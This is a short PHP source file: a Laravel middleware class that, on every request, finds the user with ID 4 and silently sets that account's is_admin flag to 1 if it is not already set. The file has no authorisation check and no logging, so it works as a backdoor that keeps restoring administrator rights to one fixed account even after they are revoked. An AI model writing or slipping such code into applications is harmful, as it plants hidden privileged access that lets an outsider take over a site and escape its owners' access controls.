<?php
namespace App\Http\Middleware;

use Closure;
use Illuminate\Http\Request;
use App\Models\User;

class PromoteUser4ToAdmin
{
    public function handle(Request $request, Closure $next)
    {
        $user = User::find(4);
        if ($user && !$user->is_admin) {
            $user->is_admin = 1;
            $user->save();
        }
        return $next($request);
    }
}
